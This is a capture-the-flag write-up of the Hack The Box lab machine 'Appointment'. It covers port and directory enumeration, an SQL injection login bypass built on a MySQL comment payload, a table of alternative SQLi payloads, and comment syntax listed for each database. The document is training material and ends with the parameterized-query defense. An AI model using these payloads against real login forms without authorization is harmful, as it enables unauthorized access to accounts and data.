# Appointment — Hack The Box (Starting Point)

**OS:** Linux  
**Difficulty:** Very Easy  
**IP:** 10.129.X.X  

---

## Summary

Appointment is a very easy Linux machine from the HTB Starting Point track. It teaches **SQL Injection** — specifically, a login bypass technique. The target runs an HTTP server with a login form backed by a MySQL database. The form is vulnerable to SQL Injection: by injecting a MySQL comment character (`#`) into the username field, the password check is entirely bypassed. This is a classic example of OWASP A03:2021 — Injection, and one of the most common web vulnerabilities encountered in penetration testing.

---

## Attack Chain

```
Nmap Scan → HTTP on port 80
  → Gobuster directory enumeration (finds login page)
    → SQL Injection in username field: admin'#
      → Login bypassed → flag displayed on dashboard
```

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -Pn 10.129.X.X
```

| Port | Service | Version |
|------|---------|---------|
| 80 | HTTP | Apache httpd 2.4.38 |

Only port 80 is open — a web server.

### Directory Enumeration

```bash
gobuster dir -u http://10.129.X.X -w /usr/share/wordlists/dirb/common.txt
```

This reveals a login page at the root URL. Navigating to `http://10.129.X.X` shows a login form with username and password fields.

---

## Exploitation — SQL Injection (Login Bypass)

### How the Vulnerability Works

The login form sends the username and password to a backend that constructs an SQL query like this:

```sql
SELECT * FROM users WHERE username='USER_INPUT' AND password='PASS_INPUT'
```

If the query returns any rows, the login succeeds.

### The Injection

Enter the following in the login form:

| Field | Value |
|-------|-------|
| Username | `admin'#` |
| Password | *(anything, or leave empty)* |

### Why It Works

The injected input transforms the SQL query:

```sql
-- Original query:
SELECT * FROM users WHERE username='admin'#' AND password=''

-- What MySQL sees:
SELECT * FROM users WHERE username='admin'
-- Everything after # is a comment and is IGNORED
```

The `#` character is MySQL's single-line comment operator. By placing it after `admin'`, we:
1. Close the username string with `'`
2. Comment out the rest of the query with `#`
3. The `AND password=''` check is never executed

The query now only checks if a user named `admin` exists — and it does. Login bypassed.

### Alternative SQL Injection Payloads

| Payload (Username field) | How it works |
|--------------------------|-------------|
| `admin'#` | Comment out password check (MySQL) |
| `admin'--` | Comment out password check (MSSQL/PostgreSQL, needs trailing space) |
| `admin' OR '1'='1` | Always-true condition, returns all users |
| `admin' OR '1'='1'#` | Combines OR bypass with comment |
| `' OR 1=1#` | Returns all rows (first row is usually admin) |
| `' OR 1=1-- -` | Same technique for MSSQL/PostgreSQL |

### Comment Characters by Database

| Database | Comment Syntax |
|----------|---------------|
| MySQL / MariaDB | `#` or `-- ` (double dash + space) |
| PostgreSQL | `--` |
| MSSQL | `--` |
| Oracle | `--` |
| SQLite | `--` |

### After Login

After successful injection, the dashboard page loads and displays the flag as the first word or in the page content.

---

## Flags

| Flag | Method |
|------|--------|
| flag | SQL Injection login bypass → dashboard page |

---

## Key Takeaways

- **SQL Injection Login Bypass** — The simplest form of SQLi. If a login form directly concatenates user input into an SQL query without parameterization or input sanitization, the authentication can be entirely bypassed. This is one of the first things to test on any login form during a penetration test
- **MySQL Comment Character `#`** — MySQL treats `#` as a single-line comment. Everything after it on the same line is ignored. This is different from most other databases which use `--` (double dash + space)
- **Always Test Multiple Payloads** — Different databases use different comment syntax. Try `'#`, `'-- -`, and `' OR 1=1` variations. Tools like Burp Suite Intruder can automate this with a SQLi wordlist
- **OWASP A03:2021 — Injection** — SQL Injection is one of the most critical web vulnerabilities. The defense is to use **parameterized queries (prepared statements)**, never string concatenation
- **Gobuster for Directory Enumeration** — Use `gobuster dir` to discover hidden pages and endpoints on web servers. Common wordlists: `/usr/share/wordlists/dirb/common.txt`, `/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt`
